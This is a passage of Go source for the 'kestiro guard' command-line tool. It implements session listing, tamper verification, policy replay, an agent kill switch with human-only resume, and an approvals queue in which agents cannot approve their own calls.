				return err
			}
			f := recorder.Filter{Agent: agent, Limit: limit}
			if since != "" {
				d, err := time.ParseDuration(since)
				if err != nil || d <= 0 {
					return core.Usage("--since must be a duration such as 24h or 30m")
				}
				f.Since = time.Now().Add(-d)
			}
			ss, err := rec.Sessions(cmd.Context(), f)
			if err != nil {
				return err
			}
			if ss == nil {
				ss = []recorder.Session{}
			}
			return app.Print(ss, func(w io.Writer) {
				if len(ss) == 0 {
					fmt.Fprintln(w, "No recorded sessions yet.")
					return
				}
				tw := tabwriter.NewWriter(w, 0, 0, 2, ' ', 0)
				fmt.Fprintln(tw, "SESSION\tAGENT\tSTARTED\tCALLS\tMODE\tFROM")
				for _, s := range ss {
					mode := policy.Mode(s.Mode).Label()
					if s.Mode == "" {
						mode = "-"
					}
					fmt.Fprintf(tw, "%s\t%s\t%s\t%d\t%s\t%s\n", s.ID, orDash(s.Agent), grdTime(s.StartedAt), s.HeadSeq, mode, orDash(s.Source))
				}
				tw.Flush()
			})
		},
	}
	cmd.Flags().StringVar(&agent, "agent", "", "only this agent")
	cmd.Flags().StringVar(&since, "since", "", "only sessions started within this long, e.g. 24h")
	cmd.Flags().IntVar(&limit, "limit", 50, "most sessions to list")
	cmd.AddCommand(newGuardSessionsShowCmd(app), newGuardSessionsVerifyCmd(app))
	return cmd
}

func orDash(s string) string {
	if s == "" {
		return "-"
	}
	return s
}

func grdSessionErr(err error, id string) error {
	if errors.Is(err, recorder.ErrNotFound) {
		return core.Usage("no session %s; list them with kestiro guard sessions", id)
	}
	return err
}

func newGuardSessionsShowCmd(app *App) *cobra.Command {
	return &cobra.Command{
		Use:   "show <session>",
		Short: "Show every recorded call in a session",
		Args:  cobra.ExactArgs(1),
		RunE: func(cmd *cobra.Command, args []string) error {
			rec, err := grdRecorder(cmd.Context(), app)
			if err != nil {
				return err
			}
			s, err := rec.Session(cmd.Context(), args[0])
			if err != nil {
				return grdSessionErr(err, args[0])
			}
			recs, err := rec.Records(cmd.Context(), s.ID)
			if err != nil {
				return err
			}
			if recs == nil {
				recs = []recorder.Record{}
			}
			return app.Print(map[string]any{"session": s, "records": recs}, func(w io.Writer) {
				fmt.Fprintf(w, "Session %s, agent %s, started %s, %s\n", s.ID, orDash(s.Agent), grdTime(s.StartedAt), grdCount(len(recs), "record"))
				grdPrintRecords(w, recs)
			})
		},
	}
}

func grdPrintRecords(w io.Writer, recs []recorder.Record) {
	tw := tabwriter.NewWriter(w, 0, 0, 2, ' ', 0)
	fmt.Fprintln(tw, "#\tTIME\tTOOL\tDECISION\tRULE\tWHY")
	for _, r := range recs {
		dec := policy.Action(r.Decision).Label()
		if r.Kind == recorder.KindDecision {
			dec = autonomy.Outcome(r.Decision).Label()
		}
		if r.WouldBe != "" && r.WouldBe != r.Decision {
			dec += " (enforce: " + policy.Action(r.WouldBe).Label() + ")"
		}
		fmt.Fprintf(tw, "%d\t%s\t%s\t%s\t%s\t%s\n", r.Seq, r.Time.Local().Format("15:04:05"), orDash(r.Tool), dec, orDash(r.RuleID), grdTrunc(r.Reason, 80)+grdAICheckNote(r.Data))
	}
	tw.Flush()
}

// grdAICheckNote says when the optional AI check could not check a result.
func grdAICheckNote(data json.RawMessage) string {
	var d struct {
		AICheck string `json:"ai_check"`
	}
	_ = json.Unmarshal(data, &d) // no data means no check
	switch d.AICheck {
	case engine.AICheckFailed:
		return " (the AI check gave no answer)"
	case engine.AICheckPartly:
		return " (too long for the AI check to read in full)"
	}
	return ""
}

func grdTrunc(s string, n int) string {
	s = strings.Join(strings.Fields(s), " ")
	if len([]rune(s)) <= n {
		return s
	}
	return string([]rune(s)[:n-1]) + "…"
}

func newGuardSessionsVerifyCmd(app *App) *cobra.Command {
	return &cobra.Command{
		Use:   "verify <session>",
		Short: "Check that a session record was not changed",
		Long:  "Recompute every record's hash and link. Exits 1 and names the first broken link when anything was changed, removed or added.",
		Args:  cobra.ExactArgs(1),
		RunE: func(cmd *cobra.Command, args []string) error {
			rec, err := grdRecorder(cmd.Context(), app)
			if err != nil {
				return err
			}
			rep, err := rec.Verify(cmd.Context(), args[0])
			if err != nil {
				return grdSessionErr(err, args[0])
			}
			if err := app.Print(rep, func(w io.Writer) { fmt.Fprintln(w, rep.Text()) }); err != nil {
				return err
			}
			if !rep.OK {
				return &core.ExitError{Code: core.ExitFindings, Err: errors.New("session record was changed")}
			}
			return nil
		},
	}
}

// ---------------------------------------------------------------------------
// kestiro guard replay

type grdReplayStep struct {
	Seq         int64  `json:"seq"`
	Tool        string `json:"tool"`
	Recorded    string `json:"recorded"`
	RecordedWhy string `json:"recorded_rule"`
	Now         string `json:"now,omitempty"`
	NowRule     string `json:"now_rule,omitempty"`
	Changed     bool   `json:"changed"`
}

func newGuardReplayCmd(app *App) *cobra.Command {
	var policyFile string
	cmd := &cobra.Command{
		Use:   "replay <session>",
		Short: "Replay a recorded session without calling any tool",
		Long: `Step through a recorded session using the recorded arguments and results. No tool is ever called.
The session is checked first; a session that was changed is not replayed.

With --policy, every recorded call is decided again under that policy file (treated as signed and enforcing)
and the decisions that would change are listed. Use it to try a policy change against real traffic.`,
		Args: cobra.ExactArgs(1),
		RunE: func(cmd *cobra.Command, args []string) error {
			rec, err := grdRecorder(cmd.Context(), app)
			if err != nil {
				return err
			}
			sess, err := rec.Session(cmd.Context(), args[0])
			if err != nil {
				return grdSessionErr(err, args[0])
			}
			var e *engine.Engine
			if policyFile != "" {
				c, err := grdLoadAsEnforcing(expandHome(policyFile))
				if err != nil {
					return err
				}
				// Checks without a database learn and keep nothing.
				e = &engine.Engine{Policy: policy.NewSet(c), Limits: engine.NewLimiter(), Watchers: []engine.Watcher{watch.New(nil)}}
			}
			var steps []grdReplayStep
			var recs []recorder.Record
			rep, err := rec.Replay(cmd.Context(), sess.ID, func(st recorder.Step) error {
				r := st.Record
				recs = append(recs, r)
				// Compare with what enforce mode decided at the time (the
				// recorded would-be decision), so monitor-mode sessions and
				// approved calls compare like for like.
				recorded := r.WouldBe
				if recorded == "" {
					recorded = r.Decision
				}
				s := grdReplayStep{Seq: r.Seq, Tool: r.Tool, Recorded: recorded, RecordedWhy: r.RuleID}
				if e != nil && r.Kind == recorder.KindCall {
					c := grdCallFromRecord(sess, r)
					d := e.Decide(c)
					if d.Action == policy.Allow {
						if lim, ok := e.Limits.(*engine.Limiter); ok {
							lim.Observe(c, d.Money, c.Time)
						}
					}
					s.Now, s.NowRule = string(d.Action), d.RuleID
					s.Changed = s.Now != recorded
				}
				steps = append(steps, s)
				return nil
			})
			if err != nil {
				if !rep.OK && rep.Broken != nil {
					return &core.ExitError{Code: core.ExitFindings, Err: err}
				}
				return err
			}
			if steps == nil {
				steps = []grdReplayStep{}
			}
			changed := 0
			for _, s := range steps {
				if s.Changed {
					changed++
				}
			}
			return app.Print(map[string]any{"session": sess, "verified": rep.OK, "steps": steps, "changed": changed}, func(w io.Writer) {
				fmt.Fprintf(w, "Replaying session %s (%s, record checked). No tools are called.\n", sess.ID, grdCount(len(steps), "step"))
				if e == nil {
					grdPrintRecords(w, recs)
					return
				}
				tw := tabwriter.NewWriter(w, 0, 0, 2, ' ', 0)
				fmt.Fprintln(tw, "#\tTOOL\tRECORDED\tWITH THIS POLICY\tRULE")
				for _, s := range steps {
					mark := ""
					if s.Changed {
						mark = "  <- changes"
					}
					now := "-"
					if s.Now != "" {
						now = policy.Action(s.Now).Label()
					}
					fmt.Fprintf(tw, "%d\t%s\t%s\t%s\t%s%s\n", s.Seq, orDash(s.Tool), policy.Action(s.Recorded).Label(), now, orDash(s.NowRule), mark)
				}
				tw.Flush()
				fmt.Fprintf(w, "%s would change.\n", grdCount(changed, "decision"))
			})
		},
	}
	cmd.Flags().StringVar(&policyFile, "policy", "", "decide every recorded call again under this policy file")
	return cmd
}

// grdCallFromRecord rebuilds a call from a record (arguments are the
// redacted ones that were stored).
func grdCallFromRecord(s recorder.Session, r recorder.Record) *engine.Call {
	c := &engine.Call{SessionID: s.ID, AgentID: s.Agent, TeamID: s.Team, Server: r.Server, Tool: r.Tool, Time: r.Time, CostUSD: r.CostUSD}
	var args map[string]any
	if json.Unmarshal(r.Args, &args) == nil {
		// Hook records wrap the arguments with the command and path
		// ({"args":..., "command":..., "path":...}). A tool whose own
		// arguments include "command" is not wrapped and is kept as is.
		if grdWrappedArgs(args) {
			c.Command, _ = args["command"].(string)
			c.Path, _ = args["path"].(string)
			inner, _ := args["args"].(map[string]any)
			args = inner
		}
		c.Args = args
	}
	var data map[string]any
	if json.Unmarshal(r.Data, &data) == nil {
		if k, ok := data["kind"].(string); ok {
			c.Kind = policy.ToolKind(k)
		}
	}
	return c
}

// grdWrappedArgs reports whether recorded arguments are the wrapper the
// pipeline writes for calls with a command or a path.
func grdWrappedArgs(args map[string]any) bool {
	if _, ok := args["args"]; !ok {
		return false
	}
	_, hasCmd := args["command"]
	_, hasPath := args["path"]
	if !hasCmd && !hasPath {
		return false
	}
	for k := range args {
		if k != "args" && k != "command" && k != "path" {
			return false
		}
	}
	return true
}

// ---------------------------------------------------------------------------
// kestiro guard kill / resume / status

type grdScopeFlags struct {
	agent, team string
	all         bool
}

func (f *grdScopeFlags) add(cmd *cobra.Command, verb string) {
	cmd.Flags().StringVar(&f.agent, "agent", "", verb+" one agent")
	cmd.Flags().StringVar(&f.team, "team", "", verb+" every agent in a team")
	cmd.Flags().BoolVar(&f.all, "all", false, verb+" every agent on this machine")
}

func (f *grdScopeFlags) request() (killswitch.Request, error) {
	n := 0
	r := killswitch.Request{}
	if f.agent != "" {
		n++
		r.Scope, r.Target = killswitch.ScopeAgent, f.agent
	}
	if f.team != "" {
		n++
		r.Scope, r.Target = killswitch.ScopeTeam, f.team
	}
	if f.all {
		n++
		r.Scope = killswitch.ScopeGlobal
	}
	if n != 1 {
		return r, core.Usage("choose exactly one of --agent <name>, --team <name> or --all")
	}
	return r, nil
}

func grdKillErr(err error) error {
	switch {
	case errors.Is(err, killswitch.ErrNeedReason), errors.Is(err, killswitch.ErrNoTarget), errors.Is(err, killswitch.ErrUnknownScope):
		return core.Usage("%v", err)
	}
	return err
}

func newGuardKillCmd(app *App) *cobra.Command {
	var scope grdScopeFlags
	var reason string
	var hard bool
	cmd := &cobra.Command{
		Use:   "kill (--agent <name> | --team <name> | --all)",
		Short: "Stop agents now",
		Long: `Stop one agent, a team, or every agent. Running Guard gateways refuse every new tool call from the
stopped agents within a second. Calls already running may finish; --hard asks gateways to close open
connections as well. The stop stays until someone resumes it with a reason (kestiro guard resume).
Every stop is recorded.`,
		Example: `  kestiro guard kill --agent billing-bot --reason "refunds look wrong"
  kestiro guard kill --all --hard`,
		Args: cobra.NoArgs,
		RunE: func(cmd *cobra.Command, args []string) error {
			r, err := scope.request()
			if err != nil {
				return err
			}
			r.Reason, r.Actor, r.Source, r.Hard = reason, grdActor(), "cli", hard
			ks, err := grdKill(cmd.Context(), app)
			if err != nil {
				return err
			}
			e, err := ks.Stop(cmd.Context(), r)
			var sigErr *killswitch.SignalError
			if errors.As(err, &sigErr) {
				app.Infof("Warning: %v", err)
				err = nil
			}
			if err != nil {
				return grdKillErr(err)
			}
			return app.Print(e, func(w io.Writer) {
				fmt.Fprintf(w, "Stopped %s. New tool calls are refused.\n", killswitch.Label(e.Scope, e.Target))
				if e.Hard {
					fmt.Fprintln(w, "Open connections are being closed too.")
				}
				fmt.Fprintf(w, "Resume with: kestiro guard resume %s --reason \"...\"\n", grdScopeArg(e))
			})
		},
	}
	scope.add(cmd, "stop")
	cmd.Flags().StringVar(&reason, "reason", "", "why (recorded)")
	cmd.Flags().BoolVar(&hard, "hard", false, "also close connections that are open now")
	return cmd
}

func grdScopeArg(e killswitch.Entry) string {
	switch e.Scope {
	case killswitch.ScopeAgent:
		return "--agent " + e.Target
	case killswitch.ScopeTeam:
		return "--team " + e.Target
	}
	return "--all"
}

func newGuardResumeCmd(app *App) *cobra.Command {
	var scope grdScopeFlags
	var reason string
	cmd := &cobra.Command{
		Use:   "resume (--agent <name> | --team <name> | --all) --reason <why>",
		Short: "Let stopped agents run again",
		Long: `Lift a stop. A reason is required and recorded with your name. Resuming one agent does not lift a
team stop or a stop of all agents that also covers it. Resuming needs an interactive terminal and your
confirmation passphrase (kestiro guard devices), so an agent running commands for you cannot lift a stop itself.`,
		Example: `  kestiro guard resume --agent billing-bot --reason "refund rule fixed and tested"`,
		Args:    cobra.NoArgs,
		RunE: func(cmd *cobra.Command, args []string) error {
			r, err := scope.request()
			if err != nil {
				return err
			}
			if strings.TrimSpace(reason) == "" {
				return core.Usage("resuming needs a reason, for example --reason \"fixed the loop in the refund job\"")
			}
			// Lifting a stop is one of the human-only actions: never from
			// an agent's own shell.
			if !grdInteractive() {
				return core.Refused("resuming needs an interactive terminal; agents cannot lift a stop themselves")
			}
			r.Reason, r.Actor, r.Source = reason, grdActor(), "cli"
			ks, err := grdKill(cmd.Context(), app)
			if err != nil {
				return err
			}
			svc, err := grdApprovals(cmd.Context(), app)
			if err != nil {
				return err
			}
			for _, on := range ks.Active() {
				if on.Scope != r.Scope || (r.Scope != killswitch.ScopeGlobal && !strings.EqualFold(on.Target, r.Target)) {
					continue
				}
				what := killswitch.Label(on.Scope, on.Target)
				if _, err := confirmHere(cmd, app, svc, approvals.Request{Source: approvals.SourceAutonomy, Kind: "resume", What: "Let " + what + " run again", Target: what,
					Who: "Kestiro", Undo: "Stop it again", Digest: approvals.ActionDigest("guard_resume", string(on.Scope), on.Target, on.ChangedAt.UTC())}); err != nil {
					return err
				}
			}
			e, err := ks.Resume(cmd.Context(), r)
			var sigErr *killswitch.SignalError
			if errors.As(err, &sigErr) {
				app.Infof("Warning: %v", err)
				err = nil
			}
			if err != nil {
				return grdKillErr(err)
			}
			still := ks.Active()
			return app.Print(map[string]any{"resumed": e, "still_stopped": still}, func(w io.Writer) {
				fmt.Fprintf(w, "Resumed %s.\n", killswitch.Label(e.Scope, e.Target))
				for _, s := range still {
					fmt.Fprintf(w, "Still stopped: %s (%s).\n", killswitch.Label(s.Scope, s.Target), s.Reason)
				}
			})
		},
	}
	scope.add(cmd, "resume")
	cmd.Flags().StringVar(&reason, "reason", "", "why it is safe to resume (required, recorded)")
	return cmd
}

func newGuardStatusCmd(app *App) *cobra.Command {
	return &cobra.Command{
		Use:   "status",
		Short: "Show stopped agents, the policy mode and waiting approvals",
		Args:  cobra.NoArgs,
		RunE: func(cmd *cobra.Command, args []string) error {
			ctx := cmd.Context()
			ks, err := grdKill(ctx, app)
			if err != nil {
				return err
			}
			p, err := grdPaths()
			if err != nil {
				return err
			}
			trusted, err := guard.TrustedKeys(p.KeysDir)
			if err != nil {
				return err
			}
			set, layers, perr := guard.LoadPolicies(p, trusted)
			mode := policy.Monitor
			if perr == nil && set.Enforcing() {
				mode = policy.Enforce
			}
			db, err := app.DB(ctx)
			if err != nil {
				return err
			}
			pending, err := approvals.New(db, approvals.Options{}).List(ctx, approvals.Filter{Status: approvals.StatusPending, Source: approvals.SourceGuard})
			if err != nil {
				return err
			}
			audit, _ := ks.Audit(ctx, 5)
			res := map[string]any{"stopped": ks.Active(), "mode": mode, "policies": layers, "pending_approvals": len(pending), "recent_changes": audit}
			if perr != nil {
				res["policy_error"] = perr.Error()
			}
			return app.Print(res, func(w io.Writer) {
				active := ks.Active()
				if len(active) == 0 {
					fmt.Fprintln(w, "No agents are stopped.")
				} else {
					fmt.Fprintln(w, "Stopped:")
					for _, e := range active {
						fmt.Fprintf(w, "  %s since %s by %s: %s\n", killswitch.Label(e.Scope, e.Target), grdTime(e.ChangedAt), e.Actor, e.Reason)
					}
				}
				switch {
				case perr != nil:
					fmt.Fprintf(w, "Policy: cannot load (%v)\n", perr)
				case len(layers) == 0:
					fmt.Fprintln(w, "Policy: none yet, watching and recording only.")
				default:
					fmt.Fprintf(w, "Policy: %s\n", mode.Label())
					for _, l := range layers {
						if l.ForcedMonitor {
							fmt.Fprintf(w, "  MONITOR ONLY: unsigned edits in %s\n", l.Path)
						}
					}
				}
				fmt.Fprintf(w, "Waiting for approval: %d\n", len(pending))
			})
		},
	}
}

// ---------------------------------------------------------------------------
// kestiro guard approvals

func newGuardApprovalsCmd(app *App) *cobra.Command {
	var all bool
	cmd := &cobra.Command{
		Use:   "approvals",
		Short: "List, approve and deny agent calls waiting for approval",
		Long: `Calls that need approval wait here. A request nobody answers is denied when it expires.
Approving needs an interactive terminal, so an agent running commands for you cannot approve its own calls.
Requests that move money, write a recovery or rotate a key also need your confirmation passphrase (kestiro guard devices).`,
		Args: cobra.NoArgs,
		RunE: func(cmd *cobra.Command, args []string) error {
			svc, err := grdApprovals(cmd.Context(), app)
			if err != nil {
				return err
			}
			f := approvals.Filter{Status: approvals.StatusPending}
			if all {
				f.Status = ""
			}
			list, err := svc.List(cmd.Context(), f)
			if err != nil {
				return err
			}
			if list == nil {
				list = []approvals.Record{}
			}
			return app.Print(list, func(w io.Writer) {
				if len(list) == 0 {
					fmt.Fprintln(w, "Nothing is waiting for approval.")
					return
				}
				for _, r := range list {
					fmt.Fprintf(w, "%s  %s\n", r.ID, r.Status.Label())
					fmt.Fprintf(w, "  What:    %s\n  Affects: %s\n  Asked by: %s\n  Undo:    %s\n  Expires: %s\n",
						r.What, r.Target, r.Who, r.UndoText(), grdTime(r.ExpiresAt))
					if whole, _ := r.Data[approvals.DataWhole].(string); whole != "" && r.Status == approvals.StatusPending {
						fmt.Fprintf(w, "  All of it:\n    %s\n", strings.ReplaceAll(whole, "\n", "\n    "))
					}
				}
			})
		},
	}
	cmd.Flags().BoolVar(&all, "all", false, "include answered and expired requests")
	cmd.AddCommand(grdDecideCmd(app, true), grdDecideCmd(app, false))
	return cmd
}

func grdApprovals(ctx context.Context, app *App) (*approvals.Service, error) {
	db, err := app.DB(ctx)
	if err != nil {
		return nil, err
	}
	return approvals.New(db, approvals.Options{}), nil
}

// grdInteractive is replaced in tests.
var grdInteractive = func() bool { return term.IsTerminal(int(os.Stdin.Fd())) }

func grdDecideCmd(app *App, approve bool) *cobra.Command {
	verb, use := "Deny", "deny <request>"
	if approve {
		verb, use = "Approve", "approve <request>"
	}
	var reason string
	cmd := &cobra.Command{
		Use:   use,
		Short: verb + " a held call",
		Args:  cobra.ExactArgs(1),
		RunE: func(cmd *cobra.Command, args []string) error {
			if approve && !grdInteractive() {
				return core.Refused("approving needs an interactive terminal; agents cannot approve their own calls")
			}
			svc, err := grdApprovals(cmd.Context(), app)
			if err != nil {
				return err
			}
			r, err := svc.Get(cmd.Context(), args[0])
			switch {
			case err != nil:
			case approve:
				r, err = approveHere(cmd, app, svc, r, reason)
			default:
				r, err = svc.Decide(cmd.Context(), args[0], approvals.Decision{By: grdActor(), Reason: reason})
			}
			switch {
			case errors.Is(err, approvals.ErrNotFound):
				return core.Usage("no approval request %s", args[0])
			case errors.Is(err, approvals.ErrSelfApproval), errors.Is(err, approvals.ErrNotApprover), errors.Is(err, approvals.ErrStepUp),
				errors.Is(err, approvals.ErrExpired), errors.Is(err, approvals.ErrAlreadyDecided):
				return core.Refused("%v", err)
			case err != nil:
				return err
			}
			return app.Print(r, func(w io.Writer) {
				fmt.Fprintf(w, "%s: %s\n", r.Status.Label(), r.What)
				if approve {
					fmt.Fprintln(w, "The agent's call runs when it retries (or at once if it is still waiting).")
				}
			})
		},
	}
	cmd.Flags().StringVar(&reason, "reason", "", "note recorded with the answer")
	return cmd
}

// grdSortedNames is used by help tests.
func grdSortedNames(cmd *cobra.Command) []string {
	var out []string
	for _, c := range cmd.Commands() {
		out = append(out, c.Name())
	}
	sort.Strings(out)
	return out
}
